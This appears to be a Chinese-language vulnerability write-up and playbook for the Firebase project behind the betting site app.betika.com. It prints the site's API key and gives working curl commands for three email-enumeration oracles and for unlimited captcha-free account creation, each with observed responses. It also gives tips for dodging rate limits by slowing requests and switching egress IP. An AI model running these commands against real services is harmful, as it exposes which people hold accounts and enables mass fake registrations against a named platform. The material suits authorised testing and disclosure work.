# Betika app.betika.com / Firebase 项目 betika-96b2b：Identity Toolkit 邮箱枚举三 oracle + 免验证码无限建号

## 结论
- **正向**：`app.betika.com` 落地页内联公开 Firebase Web 配置（apiKey `AIzaSyBAdE8ubfta3pBij0r1IFPsMZQowv-c33U`，projectId `betika-96b2b`）。该项目 Identity Toolkit **未启用 Email Enumeration Protection**，三条独立通道都能判定任意邮箱是否已注册；`accounts:signUp` 对任意邮箱**免 reCAPTCHA、免 App Check** 直接签发 idToken，可无限建号。
- **边界（负向）**：该 principal 对 Firestore / Cloud Storage / RTDB **全无权限**，身份换不到任何数据。影响止步于身份层：账号枚举 oracle + 无成本建号。

## 前置条件
1. 目标站点首页内联 Firebase 配置（`apiKey` / `projectId` / `authDomain`），公开可见，零账号、零 Cookie。
2. 任意可出网主机 + `curl`；有系统代理时直连验证建议加 `--noproxy '*'`，避免代理改写回包污染判据。
3. 校准与探测只用**自建** `example.com` 哨兵邮箱；不对真实用户邮箱做批量枚举。

## 0) 取配置
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
curl -s -A "$UA" https://app.betika.com/ -o app.html   # 200, nginx/1.14.1, ~10184B
grep -oE 'AIza[0-9A-Za-z_-]{35}' app.html | head -1
grep -oE '"projectId"\s*:\s*"[^"]+"' app.html | head -1
```
本例：
```
K=AIzaSyBAdE8ubfta3pBij0r1IFPsMZQowv-c33U
PID=betika-96b2b
```

## 1) 归属确认
```bash
curl -s "https://identitytoolkit.googleapis.com/v1/projects?key=$K"
```
返回 `projectId` 与页面一致 → key 归属确认，继续。

## 2) oracle A：accounts:createAuthUri（布尔直读，最干净）
```bash
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"identifier":"<待测邮箱>","continueUri":"http://localhost/"}'
```
| 输入 | HTTP | 响应 |
|---|---|---|
| 已注册自建邮箱 | 200 | `{"allProviders":["password"],"registered":true,"signinMethods":["password"]}` |
| 随机不存在邮箱 | 200 | `{"registered":false}` |

## 3) oracle B：accounts:signInWithPassword（错误码差分）
```bash
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<待测邮箱>","password":"totallyWrongPw1!","returnSecureToken":true}'
```
- 已注册：`400 {"error":{"message":"INVALID_PASSWORD"}}`
- 未注册：`400 {"error":{"message":"EMAIL_NOT_FOUND"}}`

该通道连真实口令库、会触发账号级节流，枚举优先用 A 或 C，不要用它刷量。

## 4) oracle C：accounts:sendOobCode PASSWORD_RESET（状态码差分）
```bash
curl -s -o /dev/null -w '%{http_code}\n' -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"requestType":"PASSWORD_RESET","email":"<待测邮箱>"}'
```
- 已注册：`200 GetOobConfirmationCodeResponse`
- 未注册：`400 EMAIL_NOT_FOUND`

副作用：对已注册邮箱会真发一封重置邮件；批量阶段只用 A 通道，不要往真人邮箱打这个。

## 5) 免验证码 / 免 App Check 建号
```bash
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"email":"artex.probe.5868@example.com","password":"Zz9!qLm2probe","returnSecureToken":true}'
```
实测 200：
```json
{"idToken":"eyJhbGciOiJSUzI1NiIs...","refreshToken":"AMf-vB...","localId":"5kzk3zSDv2XyHJ9iCOkSdvIuoJE3","expiresIn":"3600"}
```
- 未携带 reCAPTCHA token、未携带 `X-Firebase-AppCheck` 头，仍然签发 → 注册面无风控前置。
- 换邮箱即可重复执行 → 无限建号。
- refresh 续期：
```bash
curl -s -X POST "https://securetoken.googleapis.com/v1/token?key=$K" \
  -d 'grant_type=refresh_token&refresh_token=<refreshToken>'   # 200 新 id_token
```

## 6) 对照：匿名 provider 已关闭（说明是「注册全开」而非「认证全关」）
```bash
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' -d '{"returnSecureToken":true}'
# 400 ADMIN_ONLY_OPERATION
```

## 7) 数据面边界（必测，决定影响定级）
```bash
TOKEN='<上一步 idToken>'
curl -s "https://firestore.googleapis.com/v1/projects/betika-96b2b/databases/(default)/documents/users?pageSize=1" \
  -H "Authorization: Bearer $TOKEN"
# 403 {"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}
```
实测覆盖：Firestore `users` / `config` / `settings` / `profiles` / 随机集合名 + `runQuery` → 全部 403 `PERMISSION_DENIED`；`firebasestorage.googleapis.com/v0/b/betika-96b2b.appspot.com/o` 对象 GET → 403、list → 400 `rules_version=1`；`betika-96b2b-default-rtdb.firebaseio.com/.json` → 423 deactivated。
→ 身份换不到数据；只有在业务后端接受该 idToken 且不校验 `email_verified` 时才可能升级，本条未成立。

## 判据汇总
| 观测 | 判定 |
|---|---|
| createAuthUri `registered:true` / `false` | 枚举成立（Email Enumeration Protection 关闭） |
| signInWithPassword `INVALID_PASSWORD` vs `EMAIL_NOT_FOUND` | 枚举成立（第二独立通道） |
| sendOobCode 200 vs 400 `EMAIL_NOT_FOUND` | 枚举成立（第三独立通道） |
| signUp 200 + idToken，无 captcha/AppCheck | 自助注册开放、可无限建号 |
| signUp 匿名 → `ADMIN_ONLY_OPERATION` | 匿名 provider 关，邮箱 provider 开 |
| Firestore/Storage/RTDB 403/423 | 影响止步身份层，不是数据泄露 |

## 失败常见原因
- `API key not valid` / `PROJECT_NUMBER_MISMATCH`：key 与 projectId 不配套或 key 已轮换 → 回页面重抓。
- 三路全均匀：Email Enumeration Protection 已开，枚举路线到此为止（参照条目 `firebase-web-apikey-泄露的利用边界与判定清单-identity-platform-实测` 的阴性基线）。
- `ADMIN_ONLY_OPERATION`：email/password provider 关闭，建号不可用。
- `CAPTCHA_CHECK_FAILED` / `MISSING_APPCHECK_TOKEN`：reCAPTCHA 或 App Check 强制，需真实浏览器 token；headless 报 `App attestation failed`。
- 429 / `TOO_MANY_ATTEMPTS_TRY_LATER`：账号或 IP 节流 → 单发降频 2–3s、换出口。
- 走代理回包被改写 → `--noproxy '*'` 直连复测。